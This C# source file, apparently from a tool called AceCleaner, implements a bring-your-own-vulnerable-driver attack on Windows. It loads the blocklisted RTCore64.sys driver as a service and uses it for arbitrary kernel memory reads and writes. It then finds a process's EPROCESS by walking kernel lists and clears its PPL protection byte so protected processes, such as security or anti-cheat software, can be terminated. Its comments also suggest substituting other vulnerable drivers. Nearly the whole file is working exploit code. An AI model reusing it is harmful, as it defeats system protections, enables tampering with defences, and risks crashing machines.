using System.Runtime.InteropServices;
using System.Text;
using AceCleaner.Native;

namespace AceCleaner.Core;

/// <summary>任意内核内存读写抽象。不同 BYOVD 驱动只需实现这一个接口。</summary>
public interface IKernelMemory : IDisposable
{
    string Name { get; }
    bool IsAvailable { get; }
    byte[] Read(ulong address, int size);
    void Write(ulong address, ReadOnlySpan<byte> data);

    ulong ReadUInt64(ulong address);
    uint ReadUInt32(ulong address);
    void WriteByte(ulong address, byte value);
}

/// <summary>
/// 基于 RTCore64.sys（MSI Afterburner 遗留）的任意读写实现。
/// 该驱动已进入微软易受攻击驱动黑名单，Win11 22H2+ 默认拒载；
/// 需要可替换其他具备同类原语的驱动（见 README「BYOVD 驱动候选」）。
/// </summary>
public sealed class RtcCore64Memory : IKernelMemory
{
    private const uint IoctlRead  = 0x80002048;
    private const uint IoctlWrite = 0x8000204C;
    private const int PacketSize  = 0x48;   // 0x18 header + 0x30 data

    private const uint GENERIC_READ = 0x80000000;
    private const uint GENERIC_WRITE = 0x40000000;
    private const uint OPEN_EXISTING = 3;

    [StructLayout(LayoutKind.Sequential, Pack = 8)]
    private struct RwPacket
    {
        public ulong Unknown;      // +0x00 必须为 0
        public ulong Address;      // +0x08
        public uint  Size;         // +0x10
        public uint  Padding;      // +0x14
        [MarshalAs(UnmanagedType.ByValArray, SizeConst = 0x30)]
        public byte[] Data;        // +0x18
    }

    private IntPtr _device = IntPtr.Zero;

    public string Name => "RTCore64";
    public bool IsAvailable => _device != IntPtr.Zero;

    public RtcCore64Memory(string devicePath = @"\\.\RTCore64")
    {
        _device = NativeMethods.CreateFile(
            devicePath, GENERIC_READ | GENERIC_WRITE, 0, IntPtr.Zero,
            OPEN_EXISTING, 0, IntPtr.Zero);

        if (_device == new IntPtr(-1) || _device == IntPtr.Zero)
        {
            Log.Warn($"打开 {devicePath} 失败 err={Marshal.GetLastWin32Error()}（驱动未加载？）");
            _device = IntPtr.Zero;
        }
    }

    public byte[] Read(ulong address, int size)
    {
        var result = new byte[size];
        var offset = 0;

        while (offset < size)
        {
            var chunk = Math.Min(8, size - offset);   // 保守：单次最多 8 字节
            var data = Transfer(IoctlRead, address + (ulong)offset, (uint)chunk);
            Array.Copy(data, 0, result, offset, chunk);
            offset += chunk;
        }

        return result;
    }

    public void Write(ulong address, ReadOnlySpan<byte> data)
    {
        var offset = 0;
        while (offset < data.Length)
        {
            var chunk = Math.Min(8, data.Length - offset);
            Transfer(IoctlWrite, address + (ulong)offset, (uint)chunk, data.Slice(offset, chunk).ToArray());
            offset += chunk;
        }
    }

    private byte[] Transfer(uint ioctl, ulong address, uint size, byte[]? writeData = null)
    {
        var request = new RwPacket
        {
            Unknown = 0,
            Address = address,
            Size = size,
            Padding = 0,
            Data = new byte[0x30],
        };

        if (writeData is not null)
            Array.Copy(writeData, request.Data, Math.Min(writeData.Length, 0x30));

        var buffer = Marshal.AllocHGlobal(PacketSize);
        try
        {
            Marshal.StructureToPtr(request, buffer, false);

            var ok = NativeMethods.DeviceIoControl(
                _device, ioctl, buffer, PacketSize, buffer, PacketSize, out _, IntPtr.Zero);

            if (!ok)
            {
                var err = Marshal.GetLastWin32Error();
                throw new InvalidOperationException($"DeviceIoControl(0x{ioctl:X8}) 失败 err={err}");
            }

            var back = Marshal.PtrToStructure<RwPacket>(buffer);
            return back.Data ?? new byte[0x30];
        }
        finally
        {
            Marshal.FreeHGlobal(buffer);
        }
    }

    public ulong ReadUInt64(ulong address)
    {
        var b = Read(address, 8);
        return BitConverter.ToUInt64(b, 0);
    }

    public uint ReadUInt32(ulong address)
    {
        var b = Read(address, 4);
        return BitConverter.ToUInt32(b, 0);
    }

    public void WriteByte(ulong address, byte value) => Write(address, new[] { value });

    public void Dispose()
    {
        if (_device != IntPtr.Zero && _device != new IntPtr(-1))
        {
            NativeMethods.CloseHandle(_device);
            _device = IntPtr.Zero;
        }
    }
}

/// <summary>BYOVD 驱动的加载 / 卸载（临时服务 → 启动 → 用完删除）。</summary>
public static class ByovdLoader
{
    public static bool Load(string driverPath, string serviceName, out string detail)
    {
        detail = "";

        if (!File.Exists(driverPath))
        {
            detail = $"驱动文件不存在: {driverPath}";
            return false;
        }

        var scm = NativeMethods.OpenSCManager(null, null,
            NativeMethods.SC_MANAGER_CREATE_SERVICE | NativeMethods.SC_MANAGER_CONNECT);
        if (scm == IntPtr.Zero)
        {
            detail = $"OpenSCManager 失败 err={Marshal.GetLastWin32Error()}";
            return false;
        }

        try
        {
            var h = NativeMethods.CreateService(
                scm, serviceName, serviceName,
                NativeMethods.SERVICE_ALL_ACCESS,
                NativeMethods.SERVICE_KERNEL_DRIVER,
                NativeMethods.SERVICE_DEMAND_START,
                1,                       // SERVICE_ERROR_NORMAL
                driverPath,
                null, IntPtr.Zero, null, null, null);

            if (h == IntPtr.Zero)
            {
                var err = Marshal.GetLastWin32Error();
                if (err == 1073)   // ERROR_SERVICE_EXISTS
                {
                    h = NativeMethods.OpenService(scm, serviceName, NativeMethods.SERVICE_ALL_ACCESS);
                }
                if (h == IntPtr.Zero)
                {
                    detail = $"CreateService 失败 err={err}（可能被 DSE / HVCI 拦截）";
                    return false;
                }
            }

            try
            {
                if (!NativeMethods.StartService(h, 0, IntPtr.Zero))
                {
                    var err = Marshal.GetLastWin32Error();
                    // 1056 = 已在运行
                    if (err != 1056)
                    {
                        detail = $"StartService 失败 err={err}（驱动签名被拒 / 已列入黑名单）";
                        NativeMethods.DeleteService(h);
                        return false;
                    }
                }

                detail = $"驱动 {serviceName} 加载成功";
                Log.Ok(detail);
                return true;
            }
            finally
            {
                NativeMethods.CloseHandle(h);
            }
        }
        finally
        {
            NativeMethods.CloseHandle(scm);
        }
    }

    public static bool Unload(string serviceName, out string detail)
    {
        detail = "";
        var scm = NativeMethods.OpenSCManager(null, null, NativeMethods.SC_MANAGER_CONNECT);
        if (scm == IntPtr.Zero) { detail = "OpenSCManager 失败"; return false; }

        try
        {
            var h = NativeMethods.OpenService(scm, serviceName, NativeMethods.SERVICE_ALL_ACCESS);
            if (h == IntPtr.Zero) { detail = "服务不存在"; return true; }

            try
            {
                var status = new NativeMethods.SERVICE_STATUS();
                NativeMethods.ControlService(h, NativeMethods.SERVICE_CONTROL_STOP, ref status);
                var ok = NativeMethods.DeleteService(h);
                detail = ok ? "卸载成功" : $"err={Marshal.GetLastWin32Error()}";
                return ok;
            }
            finally
            {
                NativeMethods.CloseHandle(h);
            }
        }
        finally
        {
            NativeMethods.CloseHandle(scm);
        }
    }
}

/// <summary>_EPROCESS 关键字段偏移。随 Windows 版本变动，运行时需校验。</summary>
public sealed record EprocessOffsets(int UniqueProcessId, int ActiveProcessLinks, int Protection, int ImageFileName);

/// <summary>基于任意内核读写的进程操作：定位 EPROCESS、清除 PPL 保护位。</summary>
public static class KernelProcessTools
{
    // 常见版本偏移表（x64）。写错会导致 BSOD，务必用 WinDbg `dt nt!_EPROCESS` 校验。
    private static EprocessOffsets DefaultForBuild(int build) => build switch
    {
        >= 17763 and <= 19044 => new(0x2E8, 0x2F0, 0x6CA, 0x450),   // Win10 1809 ~ 21H2
        19045                 => new(0x440, 0x448, 0x6FA, 0x5A8),   // Win10 22H2
        >= 22000 and <= 22621 => new(0x440, 0x448, 0x6FA, 0x5A8),   // Win11 21H2/22H2 (需按实测微调)
        >= 22631              => new(0x440, 0x448, 0x87A, 0x5A8),   // Win11 23H2+
        _                     => new(0x440, 0x448, 0x6FA, 0x5A8),
    };

    public static EprocessOffsets GetOffsets(int? build = null)
    {
        var b = build ?? Environment.OSVersion.Version.Build;
        return DefaultForBuild(b);
    }

    /// <summary>ntoskrnl 内核基址（EnumDeviceDrivers）。</summary>
    public static ulong GetNtoskrnlBase()
    {
        uint needed = 0;
        NativeMethods.EnumDeviceDrivers(Array.Empty<IntPtr>(), 0, out needed);
        var count = (int)(needed / (uint)IntPtr.Size);

        var bases = new IntPtr[count + 8];
        if (!NativeMethods.EnumDeviceDrivers(bases, (uint)(bases.Length * IntPtr.Size), out needed))
            return 0;

        var realCount = (int)(needed / (uint)IntPtr.Size);
        var sb = new StringBuilder(260);

        for (var i = 0; i < realCount && i < bases.Length; i++)
        {
            sb.Clear();
            NativeMethods.GetDeviceDriverBaseName(bases[i], sb, 260);
            var name = sb.ToString();
            if (name.StartsWith("ntoskrnl", StringComparison.OrdinalIgnoreCase) ||
                name.StartsWith("ntkrnl", StringComparison.OrdinalIgnoreCase))
            {
                return (ulong)bases[i].ToInt64();
            }
        }

        return 0;
    }

    /// <summary>解析内核模块导出表，返回导出符号的内核虚拟地址。</summary>
    public static ulong GetKernelExport(IKernelMemory mem, ulong moduleBase, string exportName)
    {
        try
        {
            var eLfanew = mem.ReadUInt32(moduleBase + 0x3C);
            var ntHeaders = moduleBase + eLfanew;

            // IMAGE_NT_HEADERS64 → OptionalHeader(0x18) + DataDirectory(0x70)
            var exportDirRva = mem.ReadUInt32(ntHeaders + 0x18 + 0x70);
            if (exportDirRva == 0) return 0;

            var exportDir = moduleBase + exportDirRva;

            var numberOfNames = mem.ReadUInt32(exportDir + 0x24);
            var addressOfFunctions = mem.ReadUInt32(exportDir + 0x28);
            var addressOfNames = mem.ReadUInt32(exportDir + 0x2C);
            var addressOfNameOrdinals = mem.ReadUInt32(exportDir + 0x30);

            for (uint i = 0; i < numberOfNames; i++)
            {
                var nameRva = mem.ReadUInt32(moduleBase + addressOfNames + i * 4);
                var name = ReadAsciiZ(mem, moduleBase + nameRva, 64);
                if (!string.Equals(name, exportName, StringComparison.Ordinal)) continue;

                var ordinal = (ushort)mem.ReadUInt32(moduleBase + addressOfNameOrdinals + i * 2u);
                var funcRva = mem.ReadUInt32(moduleBase + addressOfFunctions + (uint)ordinal * 4u);
                return moduleBase + funcRva;
            }
        }
        catch (Exception ex)
        {
            Log.Error($"解析导出 {exportName} 失败: {ex.Message}");
        }

        return 0;
    }

    private static string ReadAsciiZ(IKernelMemory mem, ulong address, int max)
    {
        var bytes = mem.Read(address, max);
        var len = Array.IndexOf(bytes, (byte)0);
        if (len < 0) len = max;
        return Encoding.ASCII.GetString(bytes, 0, len);
    }

    /// <summary>读取 PsInitialSystemProcess 得到 System(pid=4) 的 EPROCESS 地址。</summary>
    public static ulong GetSystemEprocess(IKernelMemory mem, out ulong ntBase)
    {
        ntBase = GetNtoskrnlBase();
        if (ntBase == 0) return 0;

        var psInit = GetKernelExport(mem, ntBase, "PsInitialSystemProcess");
        if (psInit == 0) return 0;

        return mem.ReadUInt64(psInit);   // 变量内容即 EPROCESS 指针
    }

    /// <summary>遍历 ActiveProcessLinks 定位目标进程 EPROCESS。</summary>
    public static ulong FindEprocessByPid(IKernelMemory mem, uint targetPid, EprocessOffsets off)
    {
        var systemEprocess = GetSystemEprocess(mem, out _);
        if (systemEprocess == 0)
        {
            Log.Error("无法定位 System EPROCESS（PsInitialSystemProcess 解析失败）");
            return 0;
        }

        var head = systemEprocess + (ulong)off.ActiveProcessLinks;
        var current = mem.ReadUInt64(head);
        var guard = 0;

        while (current != 0 && current != head && guard++ < 4096)
        {
            var eprocess = current - (ulong)off.ActiveProcessLinks;
            var pid = mem.ReadUInt32(eprocess + (ulong)off.UniqueProcessId);

            if (pid == targetPid) return eprocess;

            current = mem.ReadUInt64(current);
        }

        return 0;
    }

    /// <summary>把 PS_PROTECTION 字节清 0，使 PPL 进程可以被正常 TerminateProcess。</summary>
    public static bool ClearProtection(IKernelMemory mem, uint pid, EprocessOffsets off, out string detail)
    {
        detail = "";

        var eprocess = FindEprocessByPid(mem, pid, off);
        if (eprocess == 0)
        {
            detail = "未找到目标 EPROCESS";
            return false;
        }

        var addr = eprocess + (ulong)off.Protection;
        var before = mem.Read(addr, 1)[0];

        if (before == 0)
        {
            detail = "进程本就未受保护";
            return true;
        }

        mem.WriteByte(addr, 0x00);
        var after = mem.Read(addr, 1)[0];

        if (after != 0)
        {
            detail = $"写入未生效 EPROCESS=0x{eprocess:X} before=0x{before:X2} after=0x{after:X2}";
            return false;
        }

        detail = $"已清除保护 EPROCESS=0x{eprocess:X} 0x{before:X2} → 0x00";
        return true;
    }

    /// <summary>诊断：dump System EPROCESS 前 0x300 字节，用于人工核对偏移。</summary>
    public static string DumpSystemEprocess(IKernelMemory mem)
    {
        var sys = GetSystemEprocess(mem, out var nt);
        if (sys == 0) return "解析 System EPROCESS 失败";

        var sb = new StringBuilder();
        sb.AppendLine($"ntoskrnl base = 0x{nt:X16}");
        sb.AppendLine($"System EPROCESS = 0x{sys:X16}");
        sb.AppendLine($"build = {Environment.OSVersion.Version.Build}");

        var data = mem.Read(sys, 0x200);
        for (var i = 0; i < data.Length; i += 16)
        {
            sb.Append($"  +0x{i:X3}  ");
            for (var j = 0; j < 16 && i + j < data.Length; j++)
                sb.Append($"{data[i + j]:X2} ");
            sb.AppendLine();
        }

        return sb.ToString();
    }
}
